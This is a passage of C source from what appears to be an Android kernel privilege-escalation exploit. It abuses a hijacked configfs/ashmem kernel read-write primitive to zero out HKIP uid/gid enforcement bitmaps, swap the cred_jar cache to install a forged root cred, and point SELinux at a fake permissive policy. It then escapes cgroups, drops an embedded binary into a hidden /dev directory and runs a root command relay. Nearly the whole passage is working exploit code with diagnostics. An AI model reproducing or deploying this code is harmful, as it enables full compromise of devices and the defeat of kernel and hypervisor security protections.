   *   hkip_init_task @0x120449dc：fork 时读 child 的 uid 位，位 != 期望(1)
   *   则 HVC(0xc6001050, bits, child_pid, 1)；EL2 对【child pid】拒绝 ->
   *   +0x2a4: brk #0x800 = BUG -> kernel_panic,init。
   *   所以 LIO 上 uid=0 进程一旦 fork 必 panic（relay hu_sock_pump /
   *   relay_run_service / tty_start / sh 内部 fork 全都踩雷，这就是此前
   *   fk3 在 sidtab scan / r1 / hvc3 node 等"随机点"panic 的统一根因）。
   * 修复：hkip_uid_root_bits（@0x142b0000，.data，pid<0x8000 的 4096B 位图）
   *   全部写 1 -> fork 时位==期望 -> 跳过 HVC -> 不 BUG；hkip_check_uid_root
   *   同样短路（uid=0 位已设）。副作用：设备的 HKIP uid 校验对我们失效，
   *   这正是提权所需。 */
  {
    /* 可选：HKIP_BITS=1 才尝试位图路线（FINAL_INIT=1 主路径不 fork relay，
     * 不需要位图；位图若被 EL2 监控写它会崩，故默认关闭）。 */
    if (!getenv("HKIP_BITS")) {
      pr_info("gate: hkip bitmap route skipped (HKIP_BITS unset)\n");
    } else {
    /* 分步诊断：先读 4B（可读性），再写 1B（可写性），最后才批量写。 */
    uint32_t probe32 = 0;
    ssize_t prr = configfs_read_once(fd, canon_addr(KIMAGE_TEXT_BASE + 0x042b0000ULL),
                                     &probe32, 4);
    pr_success("gate: hkip uid bits read4 ret=%zd val=0x%08x errno=%d\n", prr, probe32,
               errno);
    unsigned char one = 0xff;
    ssize_t pw1 = configfs_write_once(fd, canon_addr(KIMAGE_TEXT_BASE + 0x042b0000ULL),
                                      &one, 1);
    pr_success("gate: hkip uid bits write1 ret=%zd errno=%d\n", pw1, errno);
    uint32_t rb32 = 0;
    ssize_t prr2 = configfs_read_once(fd, canon_addr(KIMAGE_TEXT_BASE + 0x042b0000ULL),
                                      &rb32, 4);
    pr_success("gate: hkip uid bits read4b ret=%zd val=0x%08x\n", prr2, rb32);
    if (pw1 != 1) {
      pr_warning("gate: hkip uid bits write refused -> skip bitmap route\n");
    } else {
      unsigned char ff[128];
      memset(ff, 0xff, sizeof(ff));
      int allok = 1;
      for (uint64_t off = 0; off < 4096; off += 128) {
        ssize_t ww = configfs_write_once(fd, canon_addr(KIMAGE_TEXT_BASE + 0x042b0000ULL + off),
                                         ff, 128);
        if (ww != 128) {
          allok = 0;
          break;
        }
      }
      pr_success("gate: hkip_uid_root_bits all-1 ok=%d\n", allok);
      /* gid 位图（0x142b1000）同样分步：先写 1B 测试 */
      ssize_t pg1 = configfs_write_once(fd, canon_addr(KIMAGE_TEXT_BASE + 0x042b1000ULL),
                                        &one, 1);
      pr_success("gate: hkip gid bits write1 ret=%zd errno=%d\n", pg1, errno);
      if (pg1 == 1) {
        int gallok = 1;
        for (uint64_t off = 0; off < 4096; off += 128) {
          ssize_t ww = configfs_write_once(fd, canon_addr(KIMAGE_TEXT_BASE + 0x042b1000ULL + off),
                                           ff, 128);
          if (ww != 128) {
            gallok = 0;
            break;
          }
        }
        pr_success("gate: hkip_gid_root_bits all-1 ok=%d\n", gallok);
      }
    }
    }
  }

  /* DIAG_READ: live-verify the usercopy switches and cred_jar geometry using
   * the still-hijacked ashmem fd (misc_fops already restored, so exiting here
   * leaves no dangling fops).  Stops before any cred takeover / hvc / pipe. */
  if (getenv("DIAG_READ")) {
    uintptr_t fb = canon_addr(KIMAGE_TEXT_BASE + 0x26204ccULL);
    uintptr_t pw = canon_addr(KIMAGE_TEXT_BASE + 0x3482de4ULL);
    /* NB: bypass_usercopy_checks (+0x126206b8) is __ro_after_init/PRMEM and
     * NOT readable via configfs (translation fault); do not touch it here. */
    uintptr_t ms = canon_addr(KIMAGE_TEXT_BASE + 0x2620378ULL);
    uintptr_t vb = canon_addr(KIMAGE_TEXT_BASE + 0x3c7e810ULL);
    uintptr_t cj = canon_addr(KIMAGE_TEXT_BASE + 0x3c846d0ULL);
    uintptr_t pc = canon_addr(KIMAGE_TEXT_BASE + 0x34835f0ULL);
    uint32_t fb_v = 0, pw_v = 0;
    uint64_t ms_v = 0, vb_v = 0, jar = 0;
    configfs_read_once(fd, fb, &fb_v, 4);
    configfs_read_once(fd, pw, &pw_v, 4);
    configfs_read_once(fd, ms, &ms_v, 8);
    configfs_read_once(fd, vb, &vb_v, 8);
    configfs_read_once(fd, cj, &jar, 8);
    pr_success("[DIAG] usercopy_fallback=%u panic_on_warn=%u "
               "memstart=%016llx vabits=%llu cred_jar=%016llx\n",
               fb_v, pw_v, (unsigned long long)ms_v, (unsigned long long)vb_v,
               (unsigned long long)jar);
    uint64_t poff[8] = {0};
    configfs_read_once(fd, pc, poff, sizeof(poff));
    for (int i = 0; i < 8; i++)
      pr_success("[DIAG] per_cpu_offset[%d]=%016llx\n", i, (unsigned long long)poff[i]);
    /* DIAG_PIPE (pipe-write whitelist / per-CPU freelist) was tried and
     * REMOVED: establishing pipe phys-r/w requires reading struct page /
     * vmemmap through configfs, which faults on WLZ.  Not viable here. */
    pr_success("[DIAG] done; exiting before cred takeover\n");
    fflush(stdout);
    _exit(0);
  }

  /* ===== DUMP_AT / POKE_AT（2026-11-29 新增，屏幕超频侦察用）=====
   * 在 configfs 通道仍然有效时执行任意内核读/写：
   *   DUMP_AT="<off>:<len>[,<off>:<len>...]"  -> 读并 hexdump 到 /data/local/tmp/dump.txt
   *   POKE_AT="<off>:<hex64le>"               -> 写 8 字节
   * off 为相对 KIMAGE_TEXT_BASE 的镜像地址（与 fops.c 里 0x03834858 那种写法一致）。
   * 注意：只能碰 .data/.bss；slab 对象会被 HARDENED_USERCOPY 拦。
   * 这两个开关只用于研究，不参与正常流程。
   */
  if (getenv("DUMP_AT") || getenv("POKE_AT")) {
    const char *dspec = getenv("DUMP_AT");
    FILE *df = fopen("/data/local/tmp/dump.txt", "a");
    if (df) fprintf(df, "\n== DUMP_AT start ==\n");
    if (dspec) {
      char *dup = strdup(dspec), *sv = NULL;
      for (char *tok = strtok_r(dup, ",", &sv); tok; tok = strtok_r(NULL, ",", &sv)) {
        unsigned long long off = 0, len = 0;
        if (sscanf(tok, "%llx:%llx", &off, &len) != 2 || len == 0 || len > 0x1000) {
          pr_error("[DUMP] bad spec %s\n", tok);
          continue;
        }
        unsigned char dbuf[0x1000];
        memset(dbuf, 0, sizeof(dbuf));
        uintptr_t da = canon_addr(KIMAGE_TEXT_BASE + off);
        ssize_t dr = configfs_read_once(fd, da, dbuf, (size_t)len);
        pr_success("[DUMP] off=%#llx addr=%016llx len=%#llx ret=%zd\n",
                   off, (unsigned long long)da, len, dr);
        if (df) {
          fprintf(df, "--- %s addr=%016llx ret=%zd\n", tok, (unsigned long long)da, dr);
          for (size_t i = 0; i < (size_t)len; i += 16) {
            fprintf(df, "%04zx:", i);
            for (size_t j = 0; j < 16 && i + j < (size_t)len; j++)
              fprintf(df, " %02x", dbuf[i + j]);
            fprintf(df, "\n");
          }
        }
      }
      free(dup);
    }
    const char *pspec = getenv("POKE_AT");
    if (pspec) {
      char *dup2 = strdup(pspec), *sv2 = NULL;
      for (char *tok = strtok_r(dup2, ",", &sv2); tok; tok = strtok_r(NULL, ",", &sv2)) {
        unsigned long long off = 0, val = 0;
        if (sscanf(tok, "%llx:%llx", &off, &val) != 2) {
          pr_error("[POKE] bad spec %s\n", tok);
          continue;
        }
        uintptr_t pa = canon_addr(KIMAGE_TEXT_BASE + off);
        uint64_t w64 = (uint64_t)val;
        ssize_t wr = configfs_write_once(fd, pa, &w64, 8);
        uint64_t rb = 0;
        configfs_read_once(fd, pa, &rb, 8);
        pr_success("[POKE] off=%#llx addr=%016llx want=%016llx ret=%zd readback=%016llx\n",
                   off, (unsigned long long)pa, (unsigned long long)w64, wr,
                   (unsigned long long)rb);
        if (df) fprintf(df, "POKE %s -> ret=%zd readback=%016llx\n", tok, wr,
                        (unsigned long long)rb);
      }
      free(dup2);
    }
    if (df) { fprintf(df, "== DUMP_AT end ==\n"); fclose(df); }
  }
  if (getenv("STOP_AFTER_POKE")) {
    pr_success("[POKE] stop after dump/poke\n");
    fflush(stdout);
    _exit(0);
  }


  /* ★ 2026-11-29 撤回 LIO_DIRECT_CRED：
   * task_struct / cred 都是 slab 对象，configfs 原语是 copy_to_user/from_user，
   * 对 slab 地址会触发 HARDENED_USERCOPY 的 usercopy_abort（BUG/panic）。
   * ARCHITECTURE.md 已写明「slab 对象读被 HARDENED_USERCOPY 阻断」。
   * 只能用 fk3：内核自己 prepare_creds/commit_creds，我们只写自己 payload 页里的
   * 伪造 cred（fobj，非 slab），这才是 WLZ 验证过的路径。 */

  /* FAKEFORK3: enroll the worker's own HKIP bit through the legitimate
   * unshare(CLONE_NEWUSER) commit path, while hijacking cred_jar so that
   * commit installs a cred at our known VA (fobj).  The parent then patches
   * fobj back to init_user_ns + uid 0, and the worker forks the executor.
   *
   * Why: hkip_set_bit() BUGs when the EL2 HVC refuses; the HVC for a *child*
   * pid during fork appears to be refused while the caller's own bit is still
   * false.  unshare's commit_creds() sets cap_permitted=CAP_FULL_SET and
   * calls hkip_update_xid_root() on the CURRENT pid, which is the same
   * operation that `toybox unshare -U` performs successfully on this device.
   */
  /* ★★★ 2026-11-29 SVC_PERM_ONLY：只做 SELinux 全局 permissive
   * （hvc3 假 policydb），完全跳过 fk3 的 cred_jar 劫持。
   *
   * 动机：configfs 通道与 sidtab 扫描都已实测成功；而 fk3 的 cred_jar
   * 伪造 cache 是本轮唯一的崩溃源 —— 伪造结构 5 个字段已 100% 读回校验
   * 通过、worker/parent 的 poff 也完全一致（同一 CPU），但
   * kmem_cache_alloc 仍在执行期崩溃。permissive 只需要写
   * selinux_state.policy（.data，可写），完全不需要任何 cred 操作。
   *
   * 组合用法（同一 boot 内顺序执行）：
   *   1) lion-port SVC_PERM_ONLY=1 -> 内核进入全局 permissive
   *      （fake policydb 落在 .bss padding 页，持久、不会被回收）
   *   2) 13_uid0_reliable          -> CAPEFF 路线拿 uid=0 + 满 caps
   *   3) 加载 KSU：SELinux 已全 allow，且持有 CAP_SYS_MODULE
   */
  if (getenv("SVC_PERM_ONLY") != NULL) {
    uintptr_t st_a = canon_addr(KIMAGE_TEXT_BASE + SELINUX_STATE_OFF);
    uint64_t pol = 0;
    int have = 0;
    if (configfs_read_once(fd, st_a + SELINUX_POLICY_OFF, &pol, 8) == 8 &&
        (pol >> 48) == 0xffffULL) {
      have = 1;
    }
    pr_success("perm-only: state=%016llx policy=%016llx ok=%d\n",
               (unsigned long long)st_a, (unsigned long long)pol, have);
    if (have) {
      struct resolved_sids rsp;
      scan_sidtab(fd, &rsp);
      pr_success("perm-only: init_type=%u (must != 0)\n", rsp.init_type);
      if (rsp.init_type != 0) {
        hvc3_fake_policydb(fd, page_base, pol, rsp.init_type);
        uint64_t pol2 = 0;
        configfs_read_once(fd, st_a + SELINUX_POLICY_OFF, &pol2, 8);
        pr_success("perm-only: policy %016llx -> %016llx redirected=%d\n",
                   (unsigned long long)pol, (unsigned long long)pol2, pol2 != pol);
        root_child_done = 1;
        atomic_store(&cfi_stage_done, 1);
        SYSCHK(close(fd));
        return 1;
      }
    }
    pr_warning("perm-only: abort (policy/init_type unavailable)\n");
    return 0;
  }

  const char *env_fk3 = getenv("FAKEFORK3");
  int run_fk3 = (!env_fk3 || strcmp(env_fk3, "0") != 0);
  if (run_fk3) {
    setvbuf(stdout, NULL, _IONBF, 0);
    pr_info("rootsvc: stage enter\n");
    const char *env_svc = getenv("ROOTSVC");
    int svc_mode = (!env_svc || strcmp(env_svc, "0") != 0);
    struct sid_probe_shm {
      volatile uint32_t go;
      volatile uint32_t svc_go;
      volatile uint32_t relay_ready;
      /* Set by the parent once policydb->permissive_map carries the init
       * domain's bit: from then on the init-domain relay may read the
       * shell_data_file su.cmd channel and execve /system/bin/sh for real. */
      volatile uint32_t perm_ok;
      /* Parent stashes the inherited security blob here
       * (user memory, so it never depends on the kernel-page primitive), the
       * worker reports its setresgid/recommit outcome back for the log. */
      volatile uint64_t gid0_orig_sec;
      volatile uint32_t gid0_stage;
      volatile int32_t gid0_sg;
      volatile int32_t gid0_gr;
      volatile int32_t gid0_rs;
      volatile uint32_t gid0_uid;
      volatile uint32_t gid0_gid;
      /* Two-phase cred_jar hand-off (parent drives configfs, worker syscalls). */
      volatile uint32_t gid_r1;
      volatile uint32_t gid_r1_done;
      volatile uint32_t gid_r2;
      volatile uint32_t gid_r2_done;
      volatile uint32_t cmd_seq;
      volatile uint32_t out_done;
      volatile uint32_t out_len;
      volatile int32_t exit_status;
      volatile char cmd[512];
      volatile unsigned char out[2048];
      /* worker -> shell relay file bridge (for block-device reads that the
       * privileged worker can open but whose destination label it cannot
       * write, e.g. /data/local/tmp).  blob_off == 0xffffffff opens/truncates
       * blob_name, 0xfffffffd closes; otherwise pwrite(blob_off). */
      volatile uint32_t blob_req;
      volatile uint32_t blob_done;
      volatile uint32_t blob_off;
      volatile uint32_t blob_len;
      volatile int32_t blob_err;
      volatile char blob_name[128];
      volatile unsigned char blob_data[2048];
      /* worker -> shell relay command runner: arbitrary shell lines run in the
       * relay (uid 0, u:r:shell:s0) because the init worker cannot exec
       * /system/bin/sh. */
      volatile uint32_t run_req;
      volatile uint32_t run_done;
      volatile int32_t run_rc;
      volatile uint32_t run_len;
      volatile char run_cmd[512];
      volatile unsigned char run_out[2048];
    };
    struct sid_probe_shm *pshm = NULL;
    if (svc_mode) {
      pshm = mmap(NULL, 16384, PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1, 0);
      if (pshm == MAP_FAILED) {
        pshm = NULL;
      } else {
        memset((void *)pshm, 0, sizeof(*pshm));
      }
      signal(SIGPIPE, SIG_IGN);
    }
    struct fk3_ready {
      uint32_t stage;
      int32_t pid;
      int32_t ur_ret;
      int32_t ur_errno;
    };
    int pw[2] = {-1, -1};
    int pg[2] = {-1, -1};
    if (pipe(pw) != 0 || pipe(pg) != 0) {
      pw[0] = pw[1] = pg[0] = pg[1] = -1;
    }
    errno = 0;
    pid_t w = fork();
    int fork_errno = errno;
    if (w == 0) {
      if (pw[0] >= 0) {
        close(pw[0]);
      }
      if (pg[1] >= 0) {
        close(pg[1]);
      }
      /* Pin to the same CPU the parent uses: the fake kmem_cache's cpu_slab
       * is a per-cpu pointer computed from *this* cpu's __per_cpu_offset, so a
       * mismatch makes kmem_cache_alloc() walk a bogus slab and panic. */
      cpu_set_t s0;
      CPU_ZERO(&s0);
      CPU_SET(CORE, &s0);
      sched_setaffinity(0, sizeof(s0), &s0);
      unsigned c0 = (unsigned)CORE;
      syscall(SYS_getcpu, &c0, NULL, NULL);

      uint64_t poff = 0;
      configfs_read_once(fd, canon_addr(PER_CPU_OFFSET) + c0 * 8, &poff, sizeof(poff));
      uint64_t real_jar = 0;
      ssize_t jr =
          configfs_read_once(fd, canon_addr(CRED_JAR_SYM), &real_jar, sizeof(real_jar));
      uintptr_t fcache = page_base + 0x2000;
      uintptr_t fcpu = page_base + 0x2100;
      uintptr_t fobj = page_base + 0x2200;
      pr_info("fk3: worker=%d poff=%016llx real_jar=%016llx jr=%zd fobj=%016zx\n",
              (int)getpid(), (unsigned long long)poff, (unsigned long long)real_jar, jr,
              fobj);
      fsync(1);

      long ur = -1;
      int ue = 0;
      if (jr == 8 && (real_jar >> 48) == 0xffffULL) {
        unsigned char cb[0x100];
        memset(cb, 0, sizeof(cb));
        put64(cb, 0x00, (uint64_t)(fcpu - (uintptr_t)poff));
        put32(cb, 0x1c, 0xa8);
        for (size_t o = 0; o < sizeof(cb); o += 0x38) {
          size_t n = sizeof(cb) - o;
          if (n > 0x38) {
            n = 0x38;
          }
          configfs_write_once(fd, fcache + o, cb + o, n);
        }
        unsigned char ub[0x18];
        memset(ub, 0, sizeof(ub));
        put64(ub, 0x00, fobj);
        put64(ub, 0x10, fcpu);
        configfs_write_once(fd, fcpu, ub, sizeof(ub));
        uint64_t enc = __builtin_bswap64((uint64_t)fobj);
        configfs_write_once(fd, fobj, &enc, sizeof(enc));
        uint64_t fake_jar = fcache;
        /* CRITICAL: no syscall/log/fsync between the swap and the restore.
         * A foreign thread allocating a cred (hwid.core) inside this window
         * walks the fake cpu_slab from another CPU -> freelist poison ->
         * kmem_cache_alloc Oops.  Keep the window minimal. */
        ssize_t sw = configfs_write_once(fd, canon_addr(CRED_JAR_SYM), &fake_jar,
                                         sizeof(fake_jar));
        errno = 0;
        ur = syscall(SYS_unshare, 0x10000000 /* CLONE_NEWUSER */);
        ue = errno;
        configfs_write_once(fd, canon_addr(CRED_JAR_SYM), &real_jar, sizeof(real_jar));
        pr_info("fk3: fake jar swap=%zd unshare=%ld errno=%d uid=%u "
                "(real_jar restored)\n",
                sw, ur, ue, getuid());
        fsync(1);
      }

      struct fk3_ready rr;
      memset(&rr, 0, sizeof(rr));
      rr.stage = 1;
      rr.pid = (int32_t)getpid();
      rr.ur_ret = (int32_t)ur;
      rr.ur_errno = ue;
      if (pw[1] >= 0) {
        ssize_t rw = write(pw[1], &rr, sizeof(rr));
        (void)rw;
      }
      char go = 'G';
      if (svc_mode && pshm) {
        /* Wait until the parent has installed the uid-0 cred into fobj.
         * Forking the relay earlier makes it inherit a private copy of the
         * pre-patch cred (uid 65534) — that is why whoami used to report
         * overflowuid. */
        while (!pshm->go) {
          usleep(1000);
        }
        /* ★★ 2026-11-29 LIO 关键修复：fork 前先 enroll HKIP 位。
         * 根因（hkip_update_xid_root @0x120445b4 反汇编 + 真机 panic）：
         *   期望位 = (uid==0 || euid==0 || suid==0)，位不同才 HVC(0xc6001050)；
         *   HVC 返回非 0 走 brk #0x800 = BUG。
         * unshare 的 commit 时 uid=65534 -> 期望位 0 -> 从不调 HVC（位空）；
         * parent 直接改内存把 uid 变 0（无 commit，不经过 hkip）。
         * 此后 worker 第一次 fork relay 时，hkip_init_task 对【子 pid】调
         * HVC，而 caller 自己的位是空的 -> EL2 拒绝 -> BUG -> kernel_panic,init。
         * 修复：先 setresuid(0,0,0)（uid 已 0 也强制 commit_creds）：
         * commit_creds -> hkip_update_xid_root -> 期望 1 -> 对【当前 pid】
         * HVC 设位（与 toybox unshare -U 同路径，EL2 接受）。 */
        {
          errno = 0;
          long en = syscall(SYS_setresuid, 0, 0, 0);
          int ene = errno;
          pr_info("fk3: worker enroll setresuid ret=%ld errno=%d uid=%u gid=%u\n", en,
                  ene, (unsigned)getuid(), (unsigned)getgid());
          fsync(1);
          /* ★ 拿到 uid=0 后立刻 dump 上次 panic 的 pstore 现场（跨重启保留，
           * 本轮若稍后崩溃，下一轮就能把这个 dump 带回 PC 定位真内核栈）。 */
          if (en == 0) {
            fk3_dump_pstore();
          }
        }
        /* Fork the shell-SID relay first so the unprivileged channel survives
         * whatever the gid probe below does. */
        pr_info("fk3: worker go uid=%u gid=%u, forking relay\n", getuid(), getgid());
        fsync(1);
        {
          /* Real gid-0 root through the *legitimate* HKIP update path.
           *
           * HKIP only rejects checks when the per-pid bit is clear, and
           * commit_creds() calls hkip_update_xid_root(), which programs that
           * bit through HVC (critdata.c:140-156).  The EL2 handler has no
           * caller-privilege check, as every kernel thread being born with
           * gid 0 proves.  Our uid bit was already set by the FakeFork3
           * unshare commit and hkip_check_xid_root() short-circuits on uid,
           * so one setresgid(0) inside the SVC_SID window flips the gid bit.
           *
           * We then put the original (shell) security pointer back so the
           * relay can still exec /system/bin/sh, and commit once more
           * (setresuid(0) with unchanged ids needs no capability) so the
           * relay inherits uid=0 gid=0 with the gid bit already set.  No
           * ROP chain and no struct-page primitive are involved. */
          for (int t = 0; t < 1000 && pshm && !pshm->svc_go; t++) {
            usleep(5000);
          }
          uint64_t orig_sec = 0;
          if (pshm) {
            orig_sec = pshm->gid0_orig_sec;
          } else {
            configfs_read_once(fd, page_base + 0x2600, &orig_sec, 8);
          }
          errno = 0;
          int sg = -1;
          int sge = 0;
          {
            /* SVC_SKIP_SETRESGID=1：跳过 gid-0。uid=0 已由 fk3 的 unshare commit
             * 拿到且 HKIP uid 位已置；gid 仍为 2000 时 su/shell 照样可用，
             * 用于隔离 LIO 上 setresgid(gid_map EINVAL) 的调试。 */
            const char *skip_sg = getenv("SVC_SKIP_SETRESGID");
            if (!skip_sg || strcmp(skip_sg, "0") == 0) {
              sg = setresgid(0, 0, 0);
              sge = errno;
              pr_info("rootsvc: worker setresgid ret=%d errno=%d uid=%u gid=%u\n", sg,
                      sge, (unsigned)getuid(), (unsigned)getgid());
            } else {
              pr_warning("rootsvc: SVC_SKIP_SETRESGID -> skip gid-0\n");
            }
          }
          /* Keep the shell (2000) supplementary group, otherwise gid 0 makes
           * the relay "other" on /data/local/tmp (shell:shell 0771) and it
           * loses write access there.  Must happen now: the cred_jar is still
           * the real cache (a commit during the takeover window would alias
           * new/old onto fobj), and this init domain still has CAP_SETGID. */
          gid_t grps[3] = {0, 1000, 2000};
          errno = 0;
          int gr = setgroups(3, grps);
          int gre = errno;

          if (pshm) {
            pshm->gid0_sg = sg;
            pshm->gid0_gr = gr;
            pshm->gid0_stage = 1;
            pshm->gid0_uid = (uint32_t)getuid();
            pshm->gid0_gid = (uint32_t)getgid();
          }
          /* The setresgid commit already replaced the fobj cred with a fresh
           * slab object, and this (init) domain cannot run the ashmem ioctl
           * that the configfs primitive needs.  So the parent arms the fake
           * cred_jar cache for us and we only issue the two commits:
           *   r1 -> cred becomes fobj (parent then writes fobj->security)
           *   r2 -> live cred gets the inherited (shell) SELinux blob        */
          int rs = 0;
          if (pshm) {
            /* tight poll: the fake-jar window is open from the parent's
             * arm until r1_done+restore; every ms here is exposure.
             * ★ 2026-11-29: usleep(100) 在本机（loadavg 40+）上的实际唤醒
             * 延迟远超 100us，把窗口放大了一个数量级。换成 sched_yield：
             * 重新被调度只需几 us，同时仍会把 CPU 让给同核的 parent
             * （两者必须同核 —— fake cpu_slab 按 __per_cpu_offset[cpu] 计算）。 */
            for (long t = 0; t < 1000000L && !pshm->gid_r1; t++) {
              sched_yield();
            }
            if (pshm->gid_r1) {
              errno = 0;
              long r1 = syscall(SYS_setresuid, 0, 0, 0);
              if (r1 == 0) {
                pshm->gid_r1_done = 1;
                /* r1_done 先置位（窗口关闭）之后才允许输出。 */
                pr_info("rootsvc: worker r1 commit ok uid=%u euid=%u\n",
                        (unsigned)getuid(), (unsigned)geteuid());
                /* Between r1 and r2 this task's cred IS fobj, so
                 * cred->security == fobj->security == the page-backed tsec
                 * the parent can rewrite.  Wait for the parent's r2 signal. */
                for (int t = 0; t < 60000 && !pshm->gid_r2; t++)
                  usleep(50);
                if (pshm->gid_r2) {
                  /* Second commit: allocate a REAL cred from the restored
                   * cred_jar.  prepare_creds() copies fobj (whose security now
                   * points at our tsec template) into a genuine slab cred with
                   * a genuine SELinux blob, so the live task no longer keeps a
                   * page-backed cred/security.  put_cred(fobj) is harmless
                   * because fobj->usage is pinned by the parent. */
                  errno = 0;
                  long r2 = syscall(SYS_setresuid, 0, 0, 0);
                  int r2e = errno;
                  rs = (r2 == 0);
                  pshm->gid_r2_done = 1;
                  pr_info("rootsvc: worker r2 commit ret=%ld errno=%d uid=%u\n",
                          r2, r2e, (unsigned)getuid());
                }
              } else {
                int r1e = errno;
                pr_info("rootsvc: worker r1 setresuid FAILED ret=%ld errno=%d uid=%u gid=%u\n",
                        r1, r1e, (unsigned)getuid(), (unsigned)getgid());
                pshm->gid_r1_done = 1;
                pshm->gid_r2_done = 1;
              }
            }
          }
          if (pshm) {
            pshm->gid0_rs = rs;
            pshm->gid0_stage = 2;
            pshm->gid0_uid = (uint32_t)getuid();
            pshm->gid0_gid = (uint32_t)getgid();
          }
          gid0_dbg("worker gid0 setresgid=%d(%d) setgroups=%d(%d) recommit=%d "
                   "uid=%u gid=%u\n",
                   sg, sge, gr, gre, rs, getuid(), getgid());
          pr_info("rootsvc: worker credentials committed sg=%d(%d) gr=%d(%d) "
                  "recommit=%d uid=%u gid=%u\n",
                  sg, sge, gr, gre, rs, getuid(), getgid());
          fsync(1);
          /* Terminate any stale worker processes from previous runs */
          DIR *pd = opendir("/proc");
          if (pd) {
            struct dirent *de;
            while ((de = readdir(pd)) != NULL) {
              if (de->d_name[0] >= '0' && de->d_name[0] <= '9') {
                pid_t p = (pid_t)atoi(de->d_name);
                if (p > 1 && p != getpid() && p != getppid()) {
                  char cmdline[128];
                  snprintf(cmdline, sizeof(cmdline), "/proc/%d/cmdline", p);
                  int cf = open(cmdline, O_RDONLY);
                  if (cf >= 0) {
                    char cb[128];
                    ssize_t cr = read(cf, cb, sizeof(cb) - 1);
                    close(cf);
                    if (cr > 0) {
                      cb[cr] = 0;
                      if (strstr(cb, "sleep 3") || strstr(cb, "cve-exp64")) {
                        kill(p, SIGKILL);
                      }
                    }
                  }
                }
              }
            }
            closedir(pd);
          }
        }
        errno = 0;
        /* In init-domain mode the worker must NOT fork the relay: copy_creds()
         * on a normal fork runs prepare_creds(), which kzalloc's a fresh
         * security blob and copies our tsec *content* -- the child's
         * cred->security is then a real blob we can no longer rewrite, so its
         * sid would be frozen.  Serving directly from the worker keeps
         * cred->security == tsec (page-backed, sid rewritable). */
        const char *fi_r = getenv("SVC_FINAL_INIT");
        int init_mode_r = fi_r && strcmp(fi_r, "0") != 0;
        pid_t rl = init_mode_r ? 0 : fork();
        if (!init_mode_r) {
          pr_info("rootsvc: relay fork ret=%d errno=%d\n", (int)rl, errno);
        }
        fsync(1);
        if (rl == 0) {
          /* Detach from the exploit's controlling terminal: when the adb
           * shell exits, the pty master closes and the kernel sends SIGHUP
           * to the foreground pgrp, which used to kill the service. */
          setsid();
          signal(SIGHUP, SIG_IGN);
          signal(SIGPIPE, SIG_IGN);
          pshm->relay_ready = 1;
          pr_info("rootsvc: relay child up uid=%u gid=%u\n", getuid(), getgid());
          fsync(1);
          const char *svc_fi = getenv("SVC_FINAL_INIT");
          int no_file_chan = svc_fi && strcmp(svc_fi, "0") != 0;
          extern const unsigned char embedded_hu_start[];
          extern const unsigned char embedded_hu_end[];
          size_t hu_sz = (size_t)(embedded_hu_end - embedded_hu_start);
          /* In SVC_FINAL_INIT=0 the relay runs in the inherited shell domain
           * while hvc3 (which makes the policy permissive) is only installed
           * by the parent AFTER this fork.  mkdir/open on /dev is denied until
           * then, so retry for a few seconds instead of silently leaving hu
           * undeployed (that made FINAL_INIT=0 look like a hang). */
          int hu_ok = (hu_sz == 0);
          int cg_ok = getenv("SKIP_CGROUP") ? 1 : 0;
          int skip_hu = getenv("SKIP_HU") != NULL;
          pr_info("relay: [A] relay child up uid=%u gid=%u skip_cgroup=%d skip_hu=%d\n",
                  (unsigned)getuid(), (unsigned)getgid(), cg_ok, skip_hu);
          fsync(1);
          for (int attempt = 0; attempt < 50; attempt++) {
            if (!cg_ok) {
              pr_info("relay: [B%d] cgroup_escape\n", attempt);
              fsync(1);
              cg_ok = cgroup_escape_self();
              pr_info("relay: [C%d] cgroup_escape ret=%d\n", attempt, cg_ok);
              fsync(1);
            }
            if (!hu_ok && !skip_hu) {
              pr_info("relay: [D%d] mkdir\n", attempt);
              fsync(1);
              mkdir("/dev/.hagisk_dev", 0777);
              chmod("/dev/.hagisk_dev", 0777);
              int hfd = open("/dev/.hagisk_dev/hu",
                             O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0755);
              if (hfd >= 0) {
                size_t hoff = 0;
                while (hoff < hu_sz) {
                  ssize_t hw = write(hfd, embedded_hu_start + hoff, hu_sz - hoff);
                  if (hw <= 0)
                    break;
                  hoff += (size_t)hw;
                }
                fchmod(hfd, 0755);
                close(hfd);
                struct stat st;
                if (stat("/dev/.hagisk_dev/hu", &st) == 0 && st.st_size == (off_t)hu_sz) {
                  hu_ok = 1;
                }
              }
            }
            if (hu_ok && cg_ok)
              break;
            usleep(100000);
          }
          pr_info("rootsvc: hu deploy ok=%d size=%zu cgroup_root=%d\n", hu_ok, hu_sz,
                  cg_ok);
          if (!no_file_chan) {
            int mk = open("/dev/.hagisk_dev/su.cmd", O_WRONLY | O_CREAT, 0666);
            if (mk >= 0) {
              fchmod(mk, 0666);
              close(mk);
            }
          }
          uint32_t seen = 0;
          uint32_t bdone = 0;
          uint32_t rdone = 0;
          int bfd = -1;
          struct relay_tty rt = {-1, -1, -1, 0, 0, 0, 0, 0};
          if (no_file_chan) {
            /* Touch /system/bin/sh once: erofs defers the security xattr until
             * the inode is first resolved, and only then does the kernel insert
             * u:object_r:shell_exec:s0 into the sidtab.  Without this the SID
             * scan below cannot see it. */
            int sf = open("/system/bin/sh", O_RDONLY);
            if (sf >= 0) {
              close(sf);
            }
          }
          /* Detach relay from terminal stdio to prevent inherited fd leaks */
          int nd = open("/dev/null", O_RDWR);
          if (nd >= 0) {
            dup2(nd, 0);
            dup2(nd, 1);
            dup2(nd, 2);
            if (nd > 2)
              close(nd);
          }
          int srv_sock = hu_sock_init();
          /* ★ 诊断：RELAY_PAUSE=1 时 worker 在主循环前完全静止，
           * 等 parent 完成 hvc3（perm_ok=1）后才开始服务 —— 用于隔离
           * hvc3 期间的 worker 并发是否为崩溃源。 */
          if (getenv("RELAY_PAUSE")) {
            for (int t = 0; t < 1200 && !pshm->perm_ok; t++) {
              usleep(50000);
            }
            pr_info("relay: pause released perm_ok=%u\n", (unsigned)pshm->perm_ok);
          }
          for (;;) {
            while (waitpid(-1, NULL, WNOHANG) > 0) {
            }
            hu_sock_pump(srv_sock);
            tty_pump(&rt);
            /* ★★ 2026-11-29 关键修复：主循环加 poll 睡点。
             * hu_sock_init 把监听 socket 设成了 O_NONBLOCK，accept 立即
             * EAGAIN；tty_pump 每轮 open 不存在的 HU_CTL。整条循环无任何
             * sleep -> 以 ~10us 周期制造 syscall 风暴（waitpid+accept+open）。
             * 这与 parent 的 configfs 写（sidtab scan / hvc3 node）在
